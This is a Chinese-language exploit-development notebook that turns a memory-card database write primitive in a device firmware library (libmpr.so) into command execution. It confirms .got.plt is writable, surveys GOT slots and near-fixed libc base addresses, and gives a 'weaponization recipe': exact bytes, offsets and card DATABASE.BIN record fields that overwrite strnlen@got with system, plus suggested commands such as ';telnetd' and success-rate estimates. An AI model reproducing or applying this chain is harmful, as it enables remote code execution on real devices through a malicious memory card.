# SIDB 写原语武器化目标普查（TARGETS）

日期：2026-11-11（承 2026-11-10 sidb 面）
目标：`final/a7m5-qemu/runtime/original-usr/lib/libmpr.so`
SHA-256：`23a1cdbc1b93f49cfc921044d57dc4945619606d4ae98cdcd680c88a0449d88a`
方法：**纯离线**——12 份既有 4 GiB guest RAM 保全样本（`runtime/runs/ap-batch-v79-*`）的页表读回 +
只读静态反汇编/ELF。**未启动任何 VM**，未改固件，未用 `/tmp`（`TMPDIR=.` 于任务目录）。

工具（新增，全部只读）：

| 文件 | 作用 |
|---|---|
| `evidence/exploit/targets_survey.py` | `got`/`map` 两个模式：dump 12 样本的 libmpr `.got.plt` 全部 2409 槽 + 逐槽归属模块；枚举 `gp_db[1]+0x10000 .. +4 GiB` 窗口内全部已映射区间与模块 |
| `evidence/exploit/targets_candidates.py` | 由上面两份 JSON 生成"写哪里/写什么"候选表、逐样本偏移、以及 L=1..5 部分覆写可达性枚举（`--partial`） |
| `work-targets/{summary,candidates,partial}.json|txt` | 原始输出（`got.json` 9.7 MB、`map.json` 1.3 MB、合计约 11.8 MB） |

复现：`cd evidence/exploit && TMPDIR=. python3 targets_survey.py got && TMPDIR=. python3 targets_candidates.py --partial`
（`--roots ../work-layout/roots-all.json` 为默认值；页表遍历复用 `layout_batch.Ram`。）

---

## 0. 结论（任务 D）

**（iii）部分可行 + 明确缺口。** 三句话：

1. **`.got.plt` 确实在 RELRO 之外且运行时可写**（静态 `GNU_RELRO` 止于 `0x429000`，运行时该页 PTE
   `AP[2]=1` 只读，而 `0x429000` 起的函数槽页 `AP[2]=0` 可写；2408/2409 槽的运行时值与文件静态值不同 ⇒
   动态链接器确实写过）。**所以"GOT 可写"这一环已闭合，不是否证项。**
2. 原语能把 **任意 40 位绝对地址（低 5 字节可控，byte5 由强置 NUL 归零）** 写进任一 GOT 槽 ⇒
   这就是**任意指针写 / 控制流劫持原语**，不再是"只能写堆"。
3. 唯一缺口是"值从哪来"：写*目标偏移*需要 `delta = libmpr − gp_db[1]`（实测 3 个取值，10/12 = 83% 命中
   `0x61de8000`）；写*内容*需要目标函数绝对地址——而本固件的**核心库基址近乎固定**（`ld-2.31`
   11/11 恒 `0x7ff7fcc000`，`libc-2.31` 8/11 = `0x7ff7612000`、3/11 = `0x7ff7613000`）⇒
   **不需要 infoleak**，最坏 3×2=6 种组合盲打，最可能组合单次命中率 ≈ 8/12。

**最佳候选（已逐字节核对，见 §2.3）**：把 `strnlen@got`（libmpr+`0x42d4b0`）改成 `system`
（libc+`0x40598` = `0x7ff7652598`），紧接着 `sidb::ConvRecordInfo2RecordStructure` 的下一次
`strnlen()` 调用就执行 `system("<卡上路径字符串>")` ⇒ **以媒体管理进程/UID 执行 shell 命令**。

> **勘误（重要）**：任务书里给的 "libmpr 的 `.got.plt 0x6c18fe8..0x6c36e18`" 不成立。
> 本二进制 `.got.plt` 的 vaddr 是 **`0x428fe8..0x42db30`**（`readelf -SW`：.got `0x426ff0+0x1ff8`，
> .got.plt `0x428fe8+0x4b48` = 2409 槽）。`0x6c18fe8` 既不是节偏移也不是本模块的绝对地址。

---

## 1. A 段：libmpr 重定位段核实（决定 GOT 是否真可写）

### 1.1 静态：RELRO 覆盖到 `.got` 末尾，`.got.plt` 函数槽在 RELRO 之外

```
LOAD     0x40ebe0 vaddr 0x41ebe0 filesz 0x07a8c4 memsz 0x16b128 RW   (含 .got.plt/.data/.bss)
GNU_RELRO 0x41ebe0 filesz/memsz 0x00a420  -> 覆盖 [0x41ebe0, 0x429000)
节段映射：GNU_RELRO 含 .init_array .fini_array .data.rel.ro .dynamic .got     ← 不含 .got.plt/.data/.bss
```

| 节 | vaddr..end | 大小 | 在 RELRO 内 | 运行时可写 |
|---|---|---|---|---|
| `.init_array` | 0x41ebe0..0x41f0f8 | 0x518 | 是 | 否 |
| `.data.rel.ro` | 0x41f100..0x426dc0 | 0x7cc0 | 是 | 否 |
| `.got` | 0x426ff0..0x428fe8 | 0x1ff8 | **是**（到 0x429000） | 否 |
| **`.got.plt`** | **0x428fe8..0x42db30** | 0x4b48 = **2409 槽** | **仅前 0x18 B（GOT[0..2]）** | **是（0x429000 起）** |
| `.data` | 0x42db30..0x4994a4 | 0x6b974 | 否 | 是 |
| `.bss` | 0x4994a8..0x589d08 | 0xf0860 | 否 | 是（`gp_db`@0x506040 在此段） |

即：RELRO 边界 `0x429000` 与 `.got.plt` 起点 `0x428fe8` 只差 **0x18 = 3 槽**——恰好是
`GOT[0]=&_DYNAMIC / GOT[1]=link_map / GOT[2]=dl_runtime_resolve`。**从 slot 3（`libmpr+0x429000`）
起的全部 2406 个函数槽都在可写页内。**

### 1.2 运行时佐证 1：guest 页表里的 PTE 权限（决定性）

11 份样本一致（示例 `ap-batch-v79-20261110-065839`，libmpr=`0x7fd1680000`）：

| 目标 | VA | PTE | 解码 |
|---|---|---|---|
| `.got` 尾 + GOT[0..2] | base+0x428000 | `00e0000202555fc3` | `ur--`（AP[2]=1 **只读**） |
| `.data.rel.ro` / `.init_array` | base+0x420000 / 0x41e000 | `...c3` | `ur--` 只读 |
| **`.got.plt` 首函数槽页** | **base+0x429000** | `00e8000202666f43` | **`urw-`（AP[2]=0 可写）** |
| `.got.plt` 中段 / `strnlen` 槽页 | base+0x42b000 / 0x42d000 | `...43` | `urw-` 可写 |
| `.data` / `.bss` | base+0x42db30 / 0x500000 | `...43` | `urw-` 可写 |
| `.text` / `.rodata` | base+0x95000 / 0x370000 | `0020...c3` | `ur-x` |

⇒ 内核/链接器的 RELRO `mprotect` 确实按 `0x429000` 切分，**`.got.plt` 函数槽可写**（不只是"理论上"）。

### 1.3 运行时佐证 2：运行时值与文件静态值不同

2409 槽里 **2408 个运行时值 ≠ 静态文件值**（唯一相等的那个是运行时为 0 的 GOT[0]），
说明这一页在启动后确实被写过（`GOT[1]`=link_map 落在 brk 区 `0x5555…`，`GOT[2]`=ld
`0x7ff7fe0060` = `ld-2.31+0x14060`）。布局与 §1.2 完全吻合。

---

## 2. B 段：GOT 槽旧值普查（12 样本）

### 2.1 槽值分类（示例样本 `ap-batch-v79-20261110-084331`，libmpr=`0x7fd067d000`，`gp_db[1]=0x7f6e895000`）

| 运行时值落点 | 槽数 | 含义 |
|---|---|---|
| **libmpr+`0x8c840`**（= `.plt` PLT0） | **2152** | 未懒绑定。AArch64 PLT 语义：`GOT[n]` 初始 = `&PLT0`，靠 `x16=&GOT[n]` 定位符号 |
| libmpr 其它偏移（已绑定到模块内函数） | 180 | 例如 slot 5 → libmpr+`0x181850` |
| `libc-2.31.so` | 21 | 含 `strnlen`、`memcpy`、`free`、`open`… |
| `libstdc++.so.6.0.28` | 17 | |
| `libpthread-2.31.so` | 14 | |
| 未归属（`GOT[1]`=link_map、首页指纹未匹配者） | 10 | 如 `0x428ff0`=`0x55555e9090`（link_map 落在 brk 区） |
| `libosal_uipc` 5、`libcrypto` 4、`libosal_utm` 2、`ld-2.31` 1、`libInfraCrypt` 1、`libsecvlt` 1 | 14 | |

自校验：**2152 个未绑定槽的值在所有样本里都恰等于 `libmpr+0x8c840`**（PLT0），
且已绑定槽的 `(模块, 模块内偏移)` **跨 11~12 个样本完全恒定**（只有模块基址变）——
这既验证了本次 `.rela.plt`→槽号解析正确（2406 条 `R_AARCH64_JUMP_SLOT`，`r_offset` 从
`0x429000` 连续排布），也证明**槽↔符号映射是固件常量，不是运行时偶然**。

原始数据：`work-targets/got.json`（逐样本 2408 条：槽号、槽地址、`槽地址−gp_db[1]` 偏移、运行时值、
静态值、归属模块+偏移、符号名）。

### 2.2 关键结论：只有 L=6/L=7 可用，L=1..5 部分覆写基本无效

写模型（`sub_1f2a78` 已核实）：`sub_1f2a78` 先 `strnlen(a1,0x106)`，然后
**剥掉前 2 字节盘符**（`a1[1]==':'` 时），`strncpy(v1, a1+2, 0x1000)`，再交给
`CreateStringRecord(a0, v1, len-2, …)`。所以写进 GOT 的**第一个字节必然是 `/`（0x2f）**——
这既是内容约束，也直接决定了布局：

```
写起点 W = 槽地址 − 1（因为 content[0]='/' 必须落在前一槽的 byte7 上）
W+0        = '2f'        -> 前一槽 byte7（破坏，不可避免）
W+1..W+5   = 目标指针 byte0..byte4
W+6        = 00（CreateStringRecord 的强置 NUL）
槽 byte6/7 = 旧值 00/00（用户态指针天然如此）
```

对"能否只写一部分字节、靠旧值补高位"（任务 B.3 的核心问题）给出**严格枚举结果**
（`work-targets/partial.json`，11 样本 × 2408 槽 × {libmpr,libc,ld} 全部 FUNC 符号）：

| 需要的 L | 成立条件（目标地址字节） | 命中数 | 判定 |
|---|---|---|---|
| L=1 | 目标 byte0=0（256 B 块内偏移 0） | 140 | 只能跳到"同 256 B 块首"，需知道基址低 8 位 |
| L=2 | 目标 byte1=0（同 16 MiB 块内 `off%0x10000<0x100`） | 4077 | 例：slot 76 旧值 `…d744` → `_ZN5MprIf17RestartWriteStillEj` 等；但需知道基址 `%0x10000`（16 选 1） |
| **L=3** | 目标 byte2=0 | **0** | 需基址 16 MiB 对齐，未出现 |
| **L=4** | 目标 byte3=0 | **0** | 用户态地址 byte3 恒非 0 |
| **L=5** | 目标 byte4=0 | **0** | 用户态地址 byte4 = `0x7f`，永不为 0 |
| **L=6** | 无（byte5 由 NUL 归零，byte6/7 旧值本就 0） | 任意 | **任意 40 位地址；只需已知该地址** |

⇒ **L=1/L=2 的"部分覆写"虽存在，但都额外需要 `libmpr` 基址的低 16 位（16 选 1），比 L=6 更差；
L=3/4/5 对用户态地址结构上不可能。所以武器化只能走 L=6（全 40 位地址已知）。**

### 2.3 候选表（L=6，写起点 = 槽 − 1）

偏移公式（`CreateStringRecord` 原指令闭合，见 `dec_0x1f2248.c`）：
`dst = gp_db[1] + 0x10000 + (u32)(idx×recsize) + 10`，`idx` 由 `FindNextIndex(hdr, hdr[0x7c44])` 给出，
而 `hdr[0x44]=count`、`hdr[0x7c44]=起始提示`、`hdr[0x38]=分块大小` **全部来自攻击者提供的 DB 文件**
⇒ `idx` 可精确取任意值（把位图 `0x4000+(idx>>6)*8` 的对应位清 0、提示指向 `idx&~0x3f`、`count>idx`），
`(u32)(idx×recsize)` 可凑出任意 u32。**实测 11 样本该偏移全部 `fits_u32=True`。**

| # | 槽（libmpr 偏移） | 符号 / 调用方 | 旧值 | L | 内容（hex） | 新值 | 触发点 | 预期效果 |
|---|---|---|---|---|---|---|---|---|
| **1** | **0x42d4b0**（slot 2201） | `strnlen@GLIBC_2.17`；调用点 `sub_1f2a78+0x48`（`0x1f2ac0`）与 `CreateStringRecord`（0x1f2284/…） | libc+`0x7e9a4` | **6** | `2f 98 25 65 f7 7f`（变体 A） | **`0x7ff7652598` = system** | 下一条记录的 `sub_1f2a78`（`strnlen(a1)`） | **`system("A:/…")` = 以媒体进程身份执行命令** |
| 1b | 同上 | 同上 | 同上 | 6 | `2f 98 35 65 f7 7f`（变体 B，libc=`0x7ff7613000`） | `0x7ff7653598` = system | 同上 | 同上 |
| 2 | 0x42d4b0 | 同上 | 同上 | 6 | `2f a0 78 67 f7 7f` | `0x7ff76778a0` = popen | 同上 | `popen(cmd, <垃圾 mode>)`，不如 #1 |
| 3 | 0x4298e0（slot 287） | `strlen@GLIBC_2.17` | libc+… | 6 | 同法可算 | system | 任意 `strlen(path)` | 需另找带路径实参的调用点 |
| 4 | 0x42be70（slot 1489） | `__strncpy_chk`（写原语自身） | libc+… | — | — | — | 自身参数是 `dst` 指针 | `system(dst)` 无意义，**否** |
| 5 | 0x429170（slot 49） | `memcpy` | libc+… | — | — | — | 参数是裸指针 | 否 |
| 6 | 0x427d20（`.got`，**RELRO 内**） | `&gp_evtReadStillImageFinishedFunc` | libmpr+`0x4a2b50` | — | — | — | — | **只读，写不了**（槽在 `.got`），但见 §3.2 |

写偏移（变体 A，modal delta `0x61de8000`）：`0x422…` 见下——

```
off = (libmpr + 0x42d4b0 - 1) − (gp_db[1] + 0x10000 + 10)
    = delta + 0x32d4a5
delta = 0x61de8000 (10/12 样本) → off = 0x622054a5
delta = 0x612e3000 (1/12)      → off = 0x617004a5
delta = 0x63aee000 (1/12)      → off = 0x63f0b4a5
```

**逐字节自检**（脚本 `slot_matches_target=True`）：`W=槽−1` 写入
`2f 98 25 65 f7 7f` + 强 NUL ⇒ 槽 = `98 25 65 f7 7f 00 00 00`（LE）= `0x00007ff7652598` = `libc+0x40598`
= `system`（`readelf -sW libc-2.31.so`：`system@@GLIBC_2.17` = `__libc_system`，st_value `0x40598`）。

**为什么是 `strnlen` 而不是别的槽**：`sub_1f2a78` 的**第一条语句**就是 `strnlen(a1,0x106)`,而它正是
"写指针字节 → 写命令字符串"的同一条通路上会被反复调用的函数：
`sidb::ConvRecordInfo2RecordStructure`（`0x20f900`）按 `||` 短路顺序对 4 个路径字段依次调用
`sub_1f2a78`：
`0x3e6`（门 `0x3e5`）→ `0x2df`（门 `0x2de`）→ `0x1d8`（门 `0x1d7`）→ `0xd1`（门 `0xd0`）。
所以**同一条记录**里：第一次调用（字段 0x3e6）用真 `strnlen` 完成写指针 → 第二次调用（字段 0x2df）
的第一条指令就变成 `system("A:/…;<命令>")`。无需等第二条记录，也无需额外的堆/栈条件。

**触发链（前 10 跳已在 LAYOUT M3 闭合，本次只补第 11 跳）**：
插卡 → `mpr::Load` → `sidb::Load` → repair（`mpr::RepairM4Inconsistencies`，无用户交互）→
`GetRootSet`→`Select`→`GetRecordInfo`（0xd1 指向卡上真实 MP4）→`sidb::Update`→
`ConvRecordInfo2RecordStructure`→`sub_1f2a78(0x3e6)` = **写 `strnlen@got`** →
`sub_1f2a78(0x2df)` = **`system()`**。

---

## 3. C 段：数据段目标与窗口地图

### 3.1 `gp_db` 数组（`_ZN4sidb5gp_dbE` = libmpr+`0x506040`，5×8 B，`.bss`）

消费者：所有 sidb 入口先做 `gp_db[drive]` 取池基址，`drive` 来自 `msidconv::GetSlotID(mediaId)`
（`Update` `0x210f00` 反编译可见 `v18 = gp_db[v14*8]`）。单卡恒为 index 1（LAYOUT M2）。

| 写入槽 | 后果 | 是否升级 |
|---|---|---|
| `gp_db[2..4]` | 只有出现第二张卡（index 2）才会被消费；单卡场景**无任何消费者** | 否 |
| `gp_db[1]` | 后续所有 sidb 读/写改用新基址 ⇒ 新窗口 `[X+0x10000, X+4 GiB]`。而原语本来就能写原窗口内的任意地址，新窗口只是**上移的子集** | **否**（不产生第二条原语） |
| `gp_db[0]` | 伪媒体池 `0x17d00`，距 libmpr 约 170 GiB ⇒ 窗口外，写不到 | 否 |

⇒ **C.1 判定：`gp_db` 重定向不是"更强的二段原语"，没有额外收益。**（若要写 `gp_db[i]` 本身，
偏移 = `delta + 0x506040 + 8i`，同样可达。）

### 3.2 其它数据目标（都在可写段，且都经由 **RELRO 内**的 GLOB_DAT 槽访问 ⇒ 变量可写、指针不可写）

| 符号 | 地址 | 大小/类型 | 访问 | 覆盖后果 | 判定 |
|---|---|---|---|---|---|
| `_ZN3mpr32gp_evtReadStillImageFinishedFuncE` | 0x4a2b50 | 8 B OBJECT（`.bss`） | GOT 槽 0x427d20（**RELRO**） | 回调指针；被 `system` 覆盖后将以**事件结构指针**为第一参数调用，参数不可控；且本模块内未定位到明确的 `blr` 消费点（有界扫描未闭合） | **不足以利用**（记缺口） |
| `_ZN3mpr15g_integApiMutexE` | 0x4a15e8 | 48 B OBJECT | GOT 0x4271a0 | 锁对象损坏 ⇒ 死锁/竞态 | 仅 DoS |
| `_ZN3mpr10g_msidconvE` | 0x4a13dc | 512 B | GOT 0x427b10 | mediaId↔slot 映射表损坏 ⇒ 路由错乱 | 仅功能破坏 |
| `_ZN4sidb10g_msidconvE` | 0x4e77bc | 512 B | GOT 0x428d98 | 同上（sidb 侧） | 仅功能破坏 |
| `_ZN3mpr13gp_paramBoardE` | 0x4a15e0 | 8 B 指针 | GOT 0x428320 | 板级参数结构指针；改成任意值 ⇒ 后续读板参时 OOB 读/崩 | 仅 DoS（除非配合已知可读映射） |
| `_ZN4sidb10g_dbStatusE` | 0x4e77a8 | 20 B | GOT 0x428920 | 每 drive 状态；写 3 反而**打开**写通路（本就假设成立） | 非攻击面 |

### 3.3 窗口地图（`gp_db[1]+0x10000 .. +4 GiB`，11 样本）

原始数据 `work-targets/map.json`（逐样本 1473 个连续区间 + 129 个已识别模块）。
要点：

1. **窗口内共识别 129 个模块文件**（app/libmpr/系统库全部），全部可由本次原语触达
   （偏移公式见 §2.3，全部 `fits_u32`）。
2. **核心库基址近乎不随机化**（这是"值从哪来"的答案）：

| 模块 | 基址（11 样本） | 结论 |
|---|---|---|
| `ld-2.31.so` | **0x7ff7fcc000（11/11）** | **完全固定** |
| `libc-2.31.so` | 0x7ff7612000（8/11）、0x7ff7613000（3/11） | 2 值 |
| `libstdc++.so.6.0.28` | 0x7ff77a9000（8）、0x7ff77aa000（3） | 2 值 |
| `libpthread / libdl / libm / libcrypto / libjsoncpp / libpng / libSTMcmdexecute` | 同上 ±0x1000（2 值） | 2 值 |
| `libmpr.so` | 0x7fd067b000(7) / 0x7fd067d000(2) / 0x7fd1680000(1) / 0x7fd2381000(1) | 4 值（dlopen 位置） |
| `appFw.so`、其它 app `.so` | 0x7fc3fe8…0x7fdd571（最多 6 值） | 变化大 |

   即：**`libc`/`ld` 里的函数地址是"固件常量"，可以硬编码进卡上 DB**；`libmpr` 里的不行。
   这也解释了为什么 §2.3 选 `libc` 的 `system` 而不是"改成 libmpr 内部某个 gadget"。
3. **`gp_db[1]` 本身在 12/12 样本里是未映射的**（LAYOUT 记录的 `deltas[1].db_magic = null` 同源）：
   失败快照拍摄前 10 MiB 池已被释放/`munmap`，而 `gp_db[1]` 指针没清零（freed-not-nulled）。
   ⇒ 本图是"快照时刻"的映射，不含池本身；写目标偏移仍以 `gp_db[1]` 的**记录值**为基准，公式不受影响。
4. 窗口前段（`gp+0xa00000` 起，每 **8 MiB** 一组、每组 2 页 `urw-`）有一串规律性小映射，
   与 `gp_db[1]` 的相对偏移恒定（`0xa00000 + k*0x800000`），内容未定性——**记为观察项**，
   不是本次结论的依赖。

---

## 4. 武器化配方（可直接落成卡上 DB 记录）

**前置**（来自 LAYOUT M3，已闭合）：卡上 `PRIVATE/DATABASE/DATABASE.BIN` 10 MiB，magic=`9c0cdd8b…`，
`version@0x28=1`、`size@0x2c=0xa00000`、`count@0x44 > idx`、`recsize@0x30`/`payload@0x34`/`strchunk@0x38`
按 §2.3 选取，位图 `0x4000+(idx>>6)*8` 的 bit 清零并把 `hdr[0x7c44]` 指向 `idx&~0x3f`；
记录 `0xd0=1` 且 `0xd1` 指向卡上一份真实可解析 MP4（`repair` 的 `GetRecordInfo` 门）。

| 步骤 | 记录字段 | 值 |
|---|---|---|
| ① 写指针（L=6） | `0x3e5=1`，`0x3e6` = `"A:"` + `/\x98\x25\x65\xf7\x7f`（变体 A） | 目标 `strnlen@got`，`idx×recsize = 0x622054a5` |
| ② 执行命令 | `0x2de=1`，`0x2df` = `"A:/;…"`（`;` 后为任意 shell 命令，不含 NUL） | 同一记录的第二次 `sub_1f2a78` 即 `system()` |

**副作用**（必须写清楚）：写指针的 10 字节记录头 + 那个结构性 `/` 会破坏**前两个 GOT 槽**
（`slot 2199 = mpr::MoviePlayer::SendCodecDecOpen`、`slot 2200 = mpr::ConvertWriterIdListForShotId`，
两者在快照里都还是懒绑定槽）。`system()` 在第二次 `sub_1f2a78` 入口即触发，因此这两槽的损坏
发生在命令已执行之后——只影响后续进程存活，不影响拿到命令执行。

**成功概率与失败后果**：`delta` 猜错 ⇒ 写落到未映射页，第一条 `strb` 即 SIGSEGV（媒体进程崩，
无更坏后果，可重试）；`libc` 基址猜错 ⇒ 写到 `libc+…` 附近错位（可能落到 `libc` 其它页）。
按 12 样本分布，取 `delta=0x61de8000` + `libc=0x7ff7612000` 时命中率 ≈ 8/12 ≈ 67%；
两种变体都试则覆盖 10/12（`delta` 的 2 个离群仍需另算）。

---

## 5. 剩余缺口（诚实边界）

| # | 缺口 | 影响 | 下一步 |
|---|---|---|---|
| U1 | `0x1d8/0x2df/0x3e6` 三个路径字段是否会被 `mpr::GetRecordInfo` 当作媒体文件打开（FINDINGS 只确认 `0xd1` 被 `GetRecordInfoFromMp4` 使用） | 若会被打开，则 ① 的指针字节串必须同时是卡上真实文件名（含 `0x98` 等字节），FAT/exFAT LFN 可行性未验证 | 逐寄存器核对 `0x110b3c` 的 4 个路径字段消费点 |
| U2 | `delta` 的真实熵（12 样本只看到 3 个值，可能样本来自同一测试编排） | 盲打命中率可能被低估 | 需要更多独立上电样本，或找 `delta` 与可观测量的相关性 |
| U3 | `system()` 的参数是 `strnlen` 的实参：`"A:/…;<cmd>"`。`<cmd>` 里不能有 `0x00`；若走 `0xd1` 字段则还不能含 `/`、`:` | 命令能力受限（但 `;sh`、`;telnetd`、`;cp`(无 `/`) 等仍可用；走 U1 的非文件字段则无此限制） | 与 U1 一起确认 |
| U4 | `gp_evtReadStillImageFinishedFunc` 的调用点/实参未定位 | 少一条备选链 | 跨模块（`libMpApp`/`appFw`）xref |
| U5 | 窗口前段那串 8 MiB 间隔的 2 页映射未定性 | 目标空间地图不完整（不影响本结论） | 读其内容与 PTE 别名 |

---

## 6. 与总判定的挂钩

- LAYOUT 的"距离 root 还差写什么值到哪个槽"——**本节已给出具体槽/偏移/字节/触发点**（§2.3 + §4），
  并把"是否需要 infoleak"降级为"不需要，只需接受 ≤2~6 种基址组合的盲打"。
- 与此前 FINDINGS §5 的"未证 root"不矛盾：那次否证针对的是"池内落点只覆盖 DB 自身"；
  本次证明落点可以是 **`.got.plt`**（因为写偏移走 `CreateStringRecord` 的新槽，与目标处是否有合法记录解耦），
  且 `.got.plt` 在 RELRO 之外、运行时可写。
- 仍未做：真实卡上验证（`system` 是否被 SELinux/权限限制、媒体进程 UID 是否足以达成目标）。
  本文件所有结论均为**离线静态 + 既有 RAM 样本**层面，**未在 VM/真机执行任何写操作**。
